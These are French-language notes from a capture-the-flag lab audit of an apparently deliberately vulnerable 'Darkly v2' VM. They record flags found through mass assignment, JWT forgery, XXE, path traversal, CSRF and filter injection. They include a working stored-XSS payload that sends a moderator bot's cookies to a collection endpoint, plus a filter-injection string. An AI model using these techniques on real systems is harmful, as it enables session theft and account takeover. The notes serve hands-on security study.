# Notes - localisation des flags et des failles (Darkly v2)

Notes brutes prises pendant l'audit. Chaque bloc = une faille / un flag.

---

## === FLAGS CAPTURÉS (session du 09/12) ===

1. FLAG{r3s3t_t0k3n_w4s_just_md5_lol}  (reset password, benjamin) - déjà fait avant.
   token = md5(email), POST /reset-password/confirm. Aussi exposé comme `recovery_code`
   dans la réponse de PATCH /api/profile.

2. FLAG{just_p4tch_y0ur_0wn_r0l3_lol}  (Mass Assignment / escalade de rôle)
   - PATCH /api/profile {"role":"cadet"} -> 200 (staff/god = 403 "role not assignable").
   - Une fois cadet : GET /staff/dashboard -> contient le flag.
   - Rôles assignables par PATCH : visitor, student, cadet. PAS staff/god (-> JWT à forger).
   - Correspondance rôle <-> niveau d'accès affiché (panneau ACCESS LEVEL bas-gauche) :
     visitor=Visitor, student=Student, CADET=Staff campus, staff=Staff 42Network, god=Staff 42.
     Passer cadet allume "Staff campus". Staff 42Network / Staff 42 restent éteints
     (=staff/god, uniquement via JWT forgé).

3. FLAG{md5_1s_4_n4m3pl4t3_n0t_4_l0ck}  (flag jdoe / grades - contrôle d'accès cassé)
   - GET /api/grades?student=<id>  expose le champ `flag` de chaque note.
   - id de jdoe = z4p1cnx47mfy50f. Obtenu SANS brute force (l'API fuite le flag).
   - (le brute force hydra reste la méthode "prévue" mais inutile ici.)

Fuites bonus via PATCH /api/profile (réponse = tout l'objet user) :
   recovery_code (=flag reset), pw_hint (md5), private_note, avatar, email.

---

## === DÉTAILS TECHNIQUES CONFIRMÉS (session du 09/12) ===

### Comptes et emails (trouvés via /profile/<id>)
| login | email | role | ID (sub) |
|---|---|---|---|
| benjamin | benjamin@student.42.tech | student | 8l16vboi47dmand |
| jdoe | jdoe@student.42.tech | student | z4p1cnx47mfy50f |
| dorian | dorian@student.42.tech | student | 02g7nfbtw0k83fu |
| thanos | thanos@student.42.tech | student | sf6wtjycbyev4ah |
| anne-sophie | anne-sophie@student.42.tech | student | 0e9p852l6utwaal |
| wil | wil@42network.fr | staff | k1asdfeditojrb4 |
| emilie | emilie@42.tech | staff/god | 2na6hw2z9p1yosj |
| sophie | sophie@42.tech | god | enplwhu8jfo56oi |
Étudiants = @student.42.tech ; staff/god = autre domaine (@42.tech, @42network.fr).

### Reset password (flag benjamin)
- Token = md5(email), fuite aussi dans l'en-tête `location` de `POST /reset-password/request`.
  Ex: md5("benjamin@student.42.tech") = f1640a02eeccb971463836da7300b3ba
- Confirmer : `POST /reset-password/confirm` avec email + token + new_password.
- Marche aussi sur wil (token émis), MAIS inutile : login par mot de passe REFUSÉ
  pour staff/god ("Staff and god accounts use 42 SSO"). Pour wil -> forger le JWT.

### JWT de session (= le "JWT 42")
- Le cookie `session` EST un JWT. Header `{"alg":"HS256","typ":"JWT"}`.
- Payload: `{"sub":<id>,"login":<login>,"role":<role>,"exp":<ts>}`.
- MÊME jeton/MÊME clé pour tout le monde (student, staff, god) : seul le payload change.
- Cookie `httponly=false` (lisible en JS/inspect).
- Pour devenir wil/emilie : changer sub/login/role puis re-signer.
  Obstacle = signature HS256 -> soit alg:none, soit casser la clé secrète,
  soit lire la clé via /internal/config (XXE).

### Zone staff (commentaires HTML dans l'inspect de /staff)
- `wil: JWT config endpoint moved to /internal/config (localhost only). Do NOT expose.`
  -> la CLÉ JWT est sur /internal/config, accessible seulement en localhost = cible XXE.
- `sophie: /api/docs-internal still accessible without staff check — TODO fix in v1.4` -> doc API ouverte.
- `emilie: removed hardcoded credentials from this file (see git history if needed)`.
- `also: PATCH /api/profile accepts a "role" field. the API schema documents which
  values are valid.` -> le schema = /api/docs-internal.
- Encadré du dashboard : "Cadet access required. Try PATCH /api/profile with the right fields".
- Platform status visible sur /staff : FastAPI Running port 4942 | PocketBase Running port 8090 |
  File uploads Enabled (unrestricted) | XML parser stdlib ET (unsafe) | Session cookie httponly=false.

### API interne (GET /api/docs-internal, accessible sans être staff)
- users writable_fields: ["first_name","last_name","campus","avatar","role"].
- role_values: ["visitor","student","cadet","staff","god"], "role writable via PATCH /api/profile".
- grades: fields ["id","student","project","score","flag"],
  note: flag accessible via `GET /api/grades?student=...` (= flag jdoe/darkly !).
- PATCH role:"god" -> REFUSÉ `{"error":"role not assignable"}` (403).
  A tester : cadet, staff (l'encadré parle de "Cadet access required").

### Infra / endpoints repérés
- App FastAPI port 4942 ; PocketBase port 8090 ; SSH 2222 (depuis l'hôte, NAT VirtualBox).
- File uploads: "Enabled (unrestricted)". XML parser: "stdlib ET (unsafe)" (-> XXE).

### À NE PAS refaire : brute force parallèle agressif = a saturé puis figé la VM.
Reprendre jdoe en douceur (peu de requêtes). Reset VM si figée : `VBoxManage controlvm Darkly_v2 reset`.
OVA d'origine : C:\Users\elodie\Downloads\Darkly_v2.ova

---

## JWT staff (cookie forgé)
Forum, inspect : un JWT 42 est dans l'inspecteur. On peut fabriquer notre propre
cookie et se connecter avec les comptes du staff.

## Reset de mot de passe
Mail de Benjamin sur le forum : reset MDP, on a le token dans le lien.
Mettre le token dans le reset de MDP pour avoir le flag.

## Note privée de wil
Profil de wil : on voit le flag alors qu'on ne devrait pas (mal codé).

## Brute force jdoe
Le gars du rock, jdoe : deviner le MDP, on utilise hydra pour brute force.
Faille : MDP pas sécurisé.
Aller sur /api/grade, on trouve le flag du projet darkly.

## XSS
Newsletter : injection XSS (reflected) — PAS ENCORE FAIT.
Forum, dans New post : XSS stocké — **FAIT le 11/12** → FLAG{xss_st0r3d_1s_n0t_4_f34tur3_w1l}

### XSS stocké forum (résolu) — dossier xss_stored_flag/ (exploit.sh en une exec)
- Sink : POST /forum/new, champ `content` (réfléchi SANS échappement). Idem commentaires.
- Déclencheur : bandeau /forum annonce un "moderation bot" (HeadlessChrome) qui OUVRE
  chaque nouveau thread en ~1 min. Le flag n'est QUE dans le contexte du bot (pas le nôtre)
  -> inutile de lire son propre DOM, il faut EXFILTRER depuis le navigateur du bot.
- "Le webhook" = /api/collect : commentaire HTML dans la page de post dit
  « left /api/collect up... it logs whatever you throw at ?c= and hands it all back on GET ».
  POST=405, GET ?c=<x> logge, GET /api/collect renvoie {"captured":[{data,from,ua}]}.
- Butin : commentaire emilie « the bot opens every thread with a live session... and a
  "flag" cookie that isn't httpOnly » -> document.cookie du bot contient `flag=FLAG{...}`.
- Payload (template literal pour éviter les conflits de quotes) :
  <img src=x onerror="new Image().src=`/api/collect?c=`+encodeURIComponent(document.cookie)">
- Preuve que c'est bien le bot : from=127.0.0.1, ua=HeadlessChrome/120, JWT login=moderator.

## XXE
Parsing du XML : on peut utiliser le XXE.
Faire du XXE sur /internal/config.
On obtient un compte et un flag.

## Headers de debug
Dans home, les headers de debug sont activés.

## Upload
Si on met autre chose qu'une image, on a le flag.

## JWT - dashboard Émilie
Décoder le JWT avec python3, en refaire un ensuite.
Se connecter en tant qu'Émilie, open dashboard, on obtient le flag.

## Path traversal / download.file
Dans une requête, sur le lien, changer le contenu de download.file (ça cherche).
Même flag que celui de Morgan qui cherchait.
localhost/backup : faire la requête puis dans Network on voit /data/privateNote.
On peut le mettre dans le downloadfile=.
Ensuite par raisonnement on met un ./ avant le dossier.
Faille : mettre un redirect dans le lien.

## CSRF - settings
Faire une requête POST sur /profile/me/settings pour changer les infos, pas de
CSRF. Ne protège pas les données. D'abord trouver les champs à changer dans
l'inspecteur.

## PocketBase - injection
Flag PocketBase : dans le lien, student="42" || "42" = "42".

## DDoS
DDoS sur le site : on ne peut plus se connecter.
